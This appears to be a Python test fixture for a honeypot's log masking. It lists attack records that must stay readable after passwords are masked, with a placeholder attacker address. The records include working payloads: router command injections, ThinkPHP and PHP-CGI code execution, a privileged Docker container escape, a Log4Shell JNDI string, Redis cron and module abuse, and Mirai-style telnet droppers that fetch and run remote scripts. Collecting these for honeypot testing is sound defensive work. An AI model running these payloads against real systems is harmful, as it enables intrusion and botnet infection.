"""Attacks as they come to a trap, invented addresses: what has to stay readable although passwords are masked."""


def req(target="/", body="", method="POST", head=""):
    return f"{method} {target} HTTP/1.1\r\nHost: 192.0.2.1\r\n{head}\r\n{body}"


# (service, record, parts that must be shown)
USEFUL = [
    ("http", req("/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id>`wget http://203.0.113.9/x -O-|sh`)"), ["$(id>`wget http://203.0.113.9/x -O-|sh`)", "operation=write"]),
    ("http", req("/GponForm/diag_Form?images/", "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://203.0.113.9/a`&ipv=0"), ["/GponForm/diag_Form?images/", "busybox+wget+http://203.0.113.9/a"]),
    ("http", req("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo(md5('Hello PHPUnit'));"), ["eval-stdin.php", "<?php echo(md5('Hello PHPUnit'));"]),
    ("http", req("/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "<?php system('id'); ?>"), ["allow_url_include%3d1", "php://input", "system('id')"]),
    ("http", req("/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=curl+203.0.113.9", method="GET"), ["invokefunction", "function=call_user_func_array", "curl+203.0.113.9"]),
    ("http", req("/HNAP1/", method="GET"), ["GET /HNAP1/"]),
    ("http", req("/nmaplowercheck1766900000", method="GET"), ["/nmaplowercheck1766900000"]),
    ("http", req("/NmapUpperCheck1766900000", method="GET"), ["/NmapUpperCheck1766900000"]),
    ("http", req("/.env", method="GET", head="User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36\r\n"), ["/.env", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]),
    ("http", req("/", method="GET", head="User-Agent: Mozilla/5.0 (Linux; Android 13; SM-G960F Build/R16NW) CensysInspect/1.1; +https://about.example.org/\r\n"), ["SM-G960F Build/R16NW", "CensysInspect/1.1"]),
    ("http", req("/containers/create", '{"Image":"alpine","Cmd":["sh","-c","wget -qO- http://203.0.113.9/d | sh"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true}}'), ['"Image":"alpine"', "wget -qO- http://203.0.113.9/d | sh", '"/:/mnt"', "true"]),
    ("http", req("/solr/admin/cores?action=${jndi:ldap://203.0.113.9:1389/a}", method="GET"), ["${jndi:ldap://203.0.113.9:1389/a}"]),
    ("http", req("/", '{"jsonrpc":"2.0","method":"eth_accounts","params":[],"id":1}'), ['"method":"eth_accounts"', '"id":1']),
    ("http", req("/v1/chat/completions", '{"model":"llama3","messages":[{"role":"user","content":"What is the capital of France?"}],"stream":false}'), ['"model":"llama3"', "What is the capital of France?"]),
    ("http", req("/ctrlt/DeviceUpgrade_1", '<?xml version="1.0" ?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><u:Upgrade xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1"><NewStatusURL>$(/bin/busybox wget -g 203.0.113.9 -l /tmp/x -r /m)</NewStatusURL></u:Upgrade></s:Body></s:Envelope>'), ["$(/bin/busybox wget -g 203.0.113.9 -l /tmp/x -r /m)", "NewStatusURL"]),
    ("http", req("/wp-login.php", "log=admin&pwd=x~1&wp-submit=Log+In&redirect_to=/wp-admin/"), ["log=admin", "redirect_to=/wp-admin/"]),
    ("http", req("/login.cgi?cli=aa%20aa%27;wget%20http://203.0.113.9/sh%20-O%20-%3E%20/tmp/k;sh%20/tmp/k%27$", method="GET"), ["wget%20http://203.0.113.9/sh"]),
    ("http", req("/search?q=test&page=2&lang=en", method="GET"), ["page=2", "lang=en", "q=test"]),
    ("telnet", "root\r\nx~1\r\nenable\r\nsystem\r\nshell\r\nsh\r\n/bin/busybox ECCHI\r\ncat /proc/mounts; /bin/busybox WOPBT\r\n", ["enable", "/bin/busybox ECCHI", "cat /proc/mounts; /bin/busybox WOPBT", "root"]),
    ("telnet", "admin1\r\nx~1\r\ncd /tmp || cd /var/run; wget http://203.0.113.9/Bins.sh; chmod 777 Bins.sh; sh Bins.sh\r\n", ["cd /tmp || cd /var/run; wget http://203.0.113.9/Bins.sh; chmod 777 Bins.sh; sh Bins.sh", "admin1"]),
    ("telnet", "root\r\nx~1\r\necho -ne \"\\x7f\\x45\\x4C\\x46\\x01\" > /tmp/.d; tftp -g -l x -r mirai.arm7 203.0.113.9\r\n", ["\\x7f\\x45\\x4C\\x46\\x01", "tftp -g -l x -r mirai.arm7 203.0.113.9"]),
    ("telnet", "root\r\nx~1\r\necho Y3VybCAyMDMuMC4xMTMuOS94|base64 -d|sh\r\n", ["Y3VybCAyMDMuMC4xMTMuOS94|base64 -d|sh"]),
    ("telnet", "root\r\nx~1\r\necho root:abc~9|chpasswd; uname -a; cat /proc/cpuinfo | grep name | wc -l\r\n", ["chpasswd; uname -a; cat /proc/cpuinfo | grep name | wc -l"]),
    ("redis", "CONFIG SET dir /var/spool/cron/\r\nCONFIG SET dbfilename root\r\nSET Backup1 \"*/2 * * * * curl -fsSL http://203.0.113.9/b.sh | sh\"\r\nSAVE\r\nSLAVEOF 203.0.113.9 8886\r\nMODULE LOAD /tmp/exp.so\r\nINFO server\r\n",
     ["CONFIG SET dir /var/spool/cron/", "CONFIG SET dbfilename root", "SET Backup1", "curl -fsSL http://203.0.113.9/b.sh | sh", "SAVE", "SLAVEOF 203.0.113.9 8886", "MODULE LOAD /tmp/exp.so", "INFO server"]),
    ("redis", "EVAL 'local io_l = package.loadlib(\"/usr/lib/x86_64-linux-gnu/liblua5.1.so.0\", \"luaopen_io\"); local f = io.popen(\"id\", \"r\")' 0\r\n", ["package.loadlib", "io.popen(\\\"id\\\", \\\"r\\\")"]),
    ("ftp", "USER anonymous\r\nPASS x~1\r\nSYST\r\nPASV\r\nLIST /pub\r\nRETR Photo.scr\r\nSITE HELP\r\n", ["USER anonymous", "SYST", "LIST /pub", "RETR Photo.scr", "SITE HELP"]),
    ("smtp", "EHLO win-Clj1b0GQ6JP\r\nMAIL FROM:<spam@example.org>\r\nRCPT TO:<a@example.net>\r\n", ["EHLO", "MAIL FROM:<spam@example.org>", "RCPT TO:<a@example.net>"]),
    ("smb", "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4\r\n", ["SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4"]),
    ("smb", "SSH-2.0-libssh2_1.9.0\r\n", ["SSH-2.0-libssh2_1.9.0"]),
    ("smb", "SSH-2.0-Go\r\n", ["SSH-2.0-Go"]),
    ("rdp", "\x03\x00\x00\ufffd Cookie: mstshash=Administr\r\n", ["Administr"]),
    ("mysql", "[mysql_user=root] x", ["root"]),
    ("minecraft", "[mc=login | mc_proto=765 | mc_user=Steve_99 | mc_next=0x03 hello everybody] x", ["Steve_99", "hello everybody"]),
]
